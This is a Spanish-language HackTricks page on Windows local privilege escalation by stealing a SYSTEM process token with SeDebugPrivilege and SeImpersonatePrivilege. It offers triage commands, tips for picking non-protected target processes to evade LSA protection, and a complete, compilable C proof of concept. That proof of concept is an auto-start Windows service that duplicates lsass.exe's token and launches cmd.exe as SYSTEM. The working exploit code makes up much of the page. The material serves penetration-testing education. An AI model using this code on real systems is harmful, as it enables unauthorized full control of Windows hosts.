# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate - Copiar token

{{#include ../../banners/hacktricks-training.md}}

Esta página cubre la variante de **robo manual de tokens** , en la que un contexto de **integridad alta** que ya tiene **`SeDebugPrivilege`** y **`SeImpersonatePrivilege`** abre un proceso **SYSTEM** adecuado, **duplica su token** y **crea un nuevo proceso** con ese token.

Si solo necesitas una consola `SYSTEM` rápida desde un proceso de administrador con privilegios, consulta también:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

Si **no** tienes una ruta para obtener un identificador de proceso, pero sí tienes **`SeImpersonatePrivilege`**, la vía de **canalizaciones con nombre / Potato** suele ser más sencilla:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Evaluación rápida

Antes de probar la vía de copia del token, confirma que el proceso actual ya se encuentra en un contexto útil:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- **`SeDebugPrivilege`** es lo que te permite abrir muchos procesos **no protegidos** de SYSTEM, aunque sus DACL normalmente te lo impedirían.
- **`SeImpersonatePrivilege`** es lo que hace práctico **`CreateProcessWithTokenW`** después.
- Si la vía de copia del token solo te da un token SYSTEM débil o filtrado, róbalo de **otro proceso SYSTEM**.

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>Elige cuidadosamente el proceso de destino

La técnica suele mostrarse con **`lsass.exe`**, pero en las versiones modernas de Windows ese suele ser el **destino equivocado**:

- Si está habilitada la **protección de LSA / RunAsPPL** , **`lsass.exe`** está protegido y un proceso de administrador normal que tenga `SeDebugPrivilege` aun así no podrá abrirlo.<sup>[[2]](#references)</sup>
- Es preferible usar **procesos SYSTEM que no sean PPL** , como **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** o una instancia temprana de **`svchost.exe`** .
- Los **procesos protegidos** y algunos procesos especiales, como **`System`** o **`csrss.exe`** , no son objetivos realistas para esta técnica en modo de usuario.
- Usa **Process Hacker / Process Explorer** con privilegios elevados para comprobar que el token de destino tenga realmente los privilegios que necesitas antes de duplicarlo.

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>Detalles de las API importantes en la práctica

Muchas PoC públicas solicitan **`PROCESS_ALL_ACCESS`** y **`TOKEN_ALL_ACCESS`**, pero eso genera más ruido del necesario. En la práctica:

- Abre el proceso de destino solo con los derechos que necesites (normalmente **`PROCESS_QUERY_INFORMATION`** o **`PROCESS_QUERY_LIMITED_INFORMATION`**).
- Abre el token con los derechos necesarios para crear el proceso: **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.
- Usa **`DuplicateTokenEx(..., TokenPrimary, ...)`** para crear un **token principal**; un token de suplantación por sí solo no basta para crear un proceso nuevo.
- Si **`CreateProcessWithTokenW`** falla con **`1314`**, cambia a **`CreateProcessAsUserW`**.
- Si inicias el proceso desde un **servicio / Sesión 0**, recuerda que **`CreateProcessWithTokenW`** mantiene al proceso secundario en la **sesión del llamador**. Si necesitas un shell de escritorio visible, usa **`CreateProcessAsUserW`** y mueve el token a la sesión deseada.<sup>[[1]](#references)</sup>

Un flujo moderno mínimo sería:

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>PoC de servicio completo

El siguiente código **aprovecha los privilegios `SeDebugPrivilege` y `SeImpersonatePrivilege`** para copiar el token de un **proceso que se ejecuta como SYSTEM** y que tiene **todos los privilegios del token**. En este caso, el código se puede compilar y usar como un **binario de servicio de Windows** para verificar que la primitiva funciona.<sup>[[3]](#references)</sup>

La parte principal del **código donde se produce la elevación** está dentro de la función **`Exploit`** . Dentro de esa función puedes ver que se busca **`lsass.exe`** , se **copia su token** y, por último, se usa ese token para iniciar un nuevo **`cmd.exe`** con todos los privilegios del token copiado.

En los hosts modernos, a menudo querrás reemplazar **`lsass.exe`** por otro **proceso SYSTEM que no sea PPL** , como **`winlogon.exe`**, **`wininit.exe`** o **`services.exe`**.

Otros procesos que se ejecutan como SYSTEM y tienen todos o la mayoría de los privilegios del token son: **`services.exe`**, **`svchost.exe`** (algunos de los primeros), **`wininit.exe`**, **`csrss.exe`**... Recuerda que, por lo general, **no podrás copiar un token de un proceso protegido**.

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Función CreateProcessWithTokenW (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [Configurar la protección LSA agregada (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [Ejecutar mi programa como servicio (cboard.cprogramming.com): esqueleto de servicio de Windows usado por la PoC](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
